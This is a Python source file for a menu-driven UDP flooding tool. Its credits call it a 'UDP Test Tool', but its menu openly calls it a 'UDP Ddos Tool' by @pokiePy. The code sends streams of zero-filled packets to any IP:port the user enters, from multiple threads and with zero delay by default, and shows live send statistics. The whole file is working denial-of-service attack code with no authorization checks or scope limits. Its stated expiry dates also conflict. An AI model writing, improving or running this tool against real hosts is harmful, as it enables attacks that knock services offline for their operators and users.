import socket
import threading
import time
import sys,requests,webbrowser,os
from datetime import datetime
from rich.console import Console
from rich.table import Table
from rich.prompt import Prompt, IntPrompt
from rich.panel import Panel

def check_expiration():
    expiration_date = datetime(2026, 11, 20)
    current_date = datetime.now()
    console = Console()
    if current_date > expiration_date:
        console.print(Panel('[bold red]This version has expired!\nPlease contact @pokiePy for the updated version.[/bold red]', title='[bold red]Expiration Notice[/bold red]'))
        sys.exit(1)

def show_credits():
    console = Console()
    credits_text = '\n[bold cyan]UDP Test Tool[/bold cyan]\n[bold green]Developed by: @pokiePy[/bold green]\n[yellow]Version: 1.0[/yellow]\n[red]Expires: March 30, 2025[/red]\n'
    console.print(Panel(credits_text, title='[bold blue]Credits[/bold blue]'))
    time.sleep(2)

class UDPTest:
    def __init__(self, target_ip, target_port, packet_size, delay, threads=1):
        self.target_ip = target_ip
        self.target_port = target_port
        self.packet_size = packet_size
        self.delay = delay / 1000  # Convert ms to seconds
        self.thread_count = threads
        self.stop_flag = False
        self.packets_sent = 0
        self.start_time = None
        self.console = Console()

    def send_udp_packets(self, thread_id):
        message = b'\x00' * self.packet_size
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while not self.stop_flag:
            sock.sendto(message, (self.target_ip, self.target_port))
            self.packets_sent += 1
            time.sleep(self.delay)
        sock.close()

    def display_stats(self):
        while not self.stop_flag:
            elapsed_time = time.time() - self.start_time
            pps = self.packets_sent / elapsed_time if elapsed_time > 0 else 0
            stats_table = Table(show_header=False, box=None, style='blue')
            stats_table.add_row('Target', f'[cyan]{self.target_ip}:{self.target_port}[/cyan]')
            stats_table.add_row('Packets Sent', f'[green]{self.packets_sent:,}[/green]')
            stats_table.add_row('Elapsed Time', f'[yellow]{elapsed_time:.2f}s[/yellow]')
            stats_table.add_row('Packets/Second', f'[magenta]{pps:.2f}[/magenta]')
            stats_table.add_row('Active Threads', f'[blue]{self.thread_count}[/blue]')
            self.console.clear()
            self.console.print(Panel(stats_table, title='[bold red]UDP Test Statistics[/bold red]'))
            time.sleep(1)

    def start_test(self):
        self.start_time = time.time()
        threads = []
        stats_thread = threading.Thread(target=self.display_stats, daemon=True)
        stats_thread.start()
        for i in range(self.thread_count):
            thread = threading.Thread(target=self.send_udp_packets, args=(i + 1,), daemon=True)
            threads.append(thread)
            thread.start()

        try:
            while any(t.is_alive() for t in threads):
                time.sleep(0.1)
        except KeyboardInterrupt:
            self.stop_flag = True
            self.console.print('\n[yellow]Stopping test...[/yellow]')
            for thread in threads:
                thread.join()

def show_menu():
    console = Console()
    menu_table = Table(show_header=False, box=None, style='green')
    menu_table.add_row('[cyan]UDP Ddos Tool v2.0[/cyan]')
    menu_table.add_row('[green]By @pokiePy[/green]')
    menu_table.add_row('1. Start UDP DDOS')
    menu_table.add_row('2. Show Configuration')
    menu_table.add_row('4. Exit')
    console.print(Panel(menu_table, title='[bold green]Main Menu[/bold green]'))

def get_test_config():
    console = Console()
    config = {}
    console.print('\n[bold cyan]Test Configuration[/bold cyan]')
    target = Prompt.ask('Enter target address (IP:PORT)')
    if ':' not in target:
        console.print('[red]Invalid format. Please use IP:PORT format[/red]')
        return None
    ip, port = target.split(':')
    try:
        port = int(port)
    except ValueError:
        console.print('[red]Port must be a number[/red]')
        return None
    config['ip'] = ip
    config['port'] = port
    config['packet_size'] = IntPrompt.ask('Enter packet size (bytes)', default=1024)
    config['delay'] = IntPrompt.ask('Enter delay between packets (ms)', default=0)
    config['threads'] = IntPrompt.ask('Enter number of threads', default=1)
    return config

def show_config(config):
    if not config:
        return
    console = Console()
    config_table = Table(show_header=False, box=None, style='yellow')
    config_table.add_row('Target IP', f'[cyan]{config["ip"]}[/cyan]')
    config_table.add_row('Target Port', f'[cyan]{config["port"]}[/cyan]')
    config_table.add_row('Packet Size', f'[cyan]{config["packet_size"]} bytes[/cyan]')
    config_table.add_row('Delay', f'[cyan]{config["delay"]} ms[/cyan]')
    config_table.add_row('Threads', f'[cyan]{config["threads"]}[/cyan]')
    console.print(Panel(config_table, title='[bold yellow]Current Configuration[/bold yellow]'))

def main():
    check_expiration()
    show_credits()
    console = Console()
    config = None
    while True:
        show_menu()
        choice = Prompt.ask('Select an option', choices=['1', '2', '3', '4'])
        if choice == '1':
            if not config:
                config = get_test_config()
            if config:
                test = UDPTest(config['ip'], config['port'], config['packet_size'], config['delay'], config['threads'])
                console.print('\n[bold green]Starting UDP test...[/bold green]')
                console.print('[yellow]Press Ctrl+C to stop the test[/yellow]\n')
                test.start_test()
        elif choice == '2':
            if config:
                show_config(config)
            else:
                console.print('[yellow]No configuration set. Please start a test first.[/yellow]')
        
        elif choice == '4':
            console.print('[bold red]Exiting...[/bold red]')
            break
        console.print('\nPress Enter to continue...')
        input()

if __name__ == '__main__':
    main()